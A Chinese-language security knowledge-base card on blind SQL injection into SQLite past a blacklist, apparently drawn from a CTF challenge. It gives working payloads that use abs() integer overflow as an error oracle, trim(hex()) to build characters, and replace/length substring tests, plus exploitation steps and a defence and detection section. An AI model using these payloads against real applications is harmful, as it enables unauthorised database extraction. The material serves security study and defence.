---
id: web-generic-sqli-sqlite-blacklist-abs-overflow-trim-hex-blind
title: SQLite 黑名单盲注：abs(-2^63) 整数溢出作布尔 oracle，trim(hex()) 拼十六进制字符，replace/length 判子串
type: scenario
domain: web
path: web/generic/sqli
technique: sqlite-blacklist-blind-abs-overflow-trim-hex
tags:
- sqlite
- blind-sqli
- blacklist-bypass
- abs-overflow
- error-oracle
- trim
- hex
- replace
- bitwise
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1251
  verified_at: '2026-12-14T13:37:17+08:00'
  notes: 已对照原文与全部27张图片核对：abs(-9223372036854775808) 整数溢出作布尔 oracle、length(hex(...))&(1<<n) 逐位求十六进制长度（原文得 84）、trim(hex()) 从既有数据与字面量构造 A-F、replace/length 判子串均与原文一致；本机 sqlite3 复验 abs 最小整数溢出报错成立。
url: /docs/web/generic/sqli/web-generic-sqli-sqlite-blacklist-abs-overflow-trim-hex-blind/
draft: false
kb_aliases:
- SQLite 无引号盲注
- abs 整数溢出报错注入
- trim hex 构造字符
- replace length 盲注
- SQLite 黑名单绕过盲注
---

## 一句话结论

当 SQLite 注入点过滤了引号、空白、`substr/char/like/glob` 等大量字符与函数时，可以用 `abs(-9223372036854775808)` 的 integer overflow 报错作为布尔 oracle：先用 `length(hex(...)) & (1<<n)` 逐位求出目标十六进制长度，再用 `trim(hex(...))` 从已有表数据与浮点/十六进制字面量拼出 A-F，最后用 `replace(length(replace(flag,<猜测>,trim(0,0))),<总长>,trim(0,0))` 判断猜测是否为子串，实现无引号、无空白的逐字符盲注拖库。

## 原理

- **报错 oracle**：SQLite 的 `abs()` 对最小 64 位整数 `-9223372036854775808` 取绝对值会触发 `integer overflow`。把条件塞进 `case`：`abs(case <cond> when 0 then 0 else 0x8000000000000000 end)`，条件为真时报错、为假时正常，UPDATE 成功/失败的响应差异就是布尔信道。
- **长度提取**：`length(hex((select(flag)from(flag))))` 得到 flag 十六进制串长度；`& (1<<n)` 判断第 n 个二进制位是否为 1，16 次探测即可还原完整长度（原文得到 84）。
- **字符构造**：黑名单禁掉引号和 `char`，但没禁 `trim`/`hex`/`||`/`typeof`。SQLite 的 `hex()` 只输出 0-9A-F，于是从既有数据（vote 表的 `dog/cat/zebra/koala`）与字面量（`typeof(.1)`、`0xffffffffffffffff`、`0.1`）的 hex 结果里用 `trim(x,<要删的字符集>)` 去掉多余字符，即可得到 A-F：
  - `trim(hex((select(name)from(vote)where(case(id)when(3)then(1)end))),12567)` → `7A65627261` 去掉 `12567` 得 `A`；
  - `trim(hex(typeof(.1)),12567)` → `C`；`trim(hex(0xffffffffffffffff),123)` → `D`；`trim(hex(0.1),1230)` → `E`；`trim(hex((select(name)...id=1)),467)` → `F`；
  - `B` 由 `trim(hex(...koala...),16||C||F)` 拼出；`trim(0,0)` 表示空字符串。
- **子串判断**：`replace(flag,<猜测>,trim(0,0))` 在猜测命中时把匹配部分替换为空，`length()` 变短；再 `replace(<长度>,<总长>,trim(0,0))`：长度等于总长时被替换成空串（false/0），不等于时保留数字（true/非 0），配合 `case` + `abs` 触发/不触发报错。
- **为什么成立**：黑名单按字符与关键字过滤，但 SQLite 的类型转换、内置函数组合（`hex`/`trim`/`replace`/`length`/`||`/位运算）足以等价表达任意字符与比较；报错与否是天然布尔信道，无需引号、无需 `substr`。

## 触发条件

- 后端为 SQLite，注入值进入数字型上下文（如 `UPDATE vote SET count=count+1 WHERE id = ${id}`），未参数化。
- 黑名单过滤引号、空白、`char/substr/like/glob/limit/order/union/join` 等，但未禁用 `abs/trim/hex/replace/length/typeof/case/||/&/<<`。
- 错误信息（如 `An error occurred while updating database`）或成功/失败响应可区分。

## 利用步骤

1. 用 `id=abs(case(1)when(1)then(0)else(0x8000000000000000)end)` 与恒假条件对比，确认报错差异即布尔 oracle。
2. 逐位求长度：`abs(case(length(hex((select(flag)from(flag))))&{1<<n})when(0)then(0)else(0x8000000000000000)end)`。
3. 按目标表已有数据构造 A-F 映射（见 PoC），用 `||` 拼出任意十六进制串。
4. 已知前缀（如 `flag{` 的 hex `666C61677B`）逐字符爆破：对候选字符 x 拼出 `hex(前缀+x)`，用 `replace/length` 判断是否为 flag 子串。
5. 循环直到长度用尽，`unhex` 还原明文。

## PoC

长度探测：

```text
abs(case(length(hex((select(flag)from(flag))))&{1<<n})when(0)then(0)else(0x8000000000000000)end)
```

字符表构造（示例，表名/列名按目标调整）：

```text
A = trim(hex((select(name)from(vote)where(case(id)when(3)then(1)end))),12567)
C = trim(hex(typeof(.1)),12567)
D = trim(hex(0xffffffffffffffff),123)
E = trim(hex(0.1),1230)
F = trim(hex((select(name)from(vote)where(case(id)when(1)then(1)end))),467)
B = trim(hex((select(name)from(vote)where(case(id)when(4)then(1)end))),16||C||F)
```

子串判断（l 为总十六进制长度，t 为 `hex(前缀+x)` 的字符表达式）：

```text
abs(case(replace(length(replace(hex((select(flag)from(flag))),{t},trim(0,0))),{l},trim(0,0)))when(trim(0,0))then(0)else(0x8000000000000000)end)
```

原文脚本按此逐字符爆破，长度 84 与逐位结果一致；`sqlite3` 本地验证 `select abs(-9223372036854775808);` 返回 `Error: integer overflow`。

## 变体与关联

- MySQL 同样存在 `abs(-9223372036854775808)` 溢出报错，可作为同类布尔 oracle；SQLite 还可换 `randomblob` 时间盲注。
- 关联既有卡：[[web-generic-sqli-sqlite-boolean-blind-tab-bypass]]（`%09` 代替空格的布尔盲注）、[[web-generic-sqli-sqlite-union-values-select-filter-bypass]]、[[web-generic-sqli-sqlite-metadata-enumeration-randomblob-timeblind]]、[[web-generic-sqli-sqlite-newline-join-comma-bypass]]。
- 变体：若 `trim` 被禁，可用 `replace`/`ltrim`/`rtrim` 或 `printf` 构造字符；若 `hex` 被禁，可用 `typeof`、`quote` 等产生字母。
- 边界：参数化查询、注入点只接受纯数字（如 `intval`/强类型绑定）、错误信息完全统一且无状态差异时失效。

## 检测与防御

- 防御：全部使用参数化查询/预编译绑定；数字参数显式强转；数据库错误不返回给客户端，统一错误页并记录内部日志。
- 检测：参数中出现 `abs(`、`hex(`、`trim(`、`replace(`、`length(`、`typeof`、`||`、`&`、`<<`、`case when` 等组合特征；同一 id 参数高频重复请求且成功/失败交替；WAF 规则补充 SQLite 函数组合与整数溢出 payload。
- 加固：最小权限数据库账号（只允许 UPDATE 必要表）、关闭不必要的函数扩展，监控异常 SQL 错误日志。
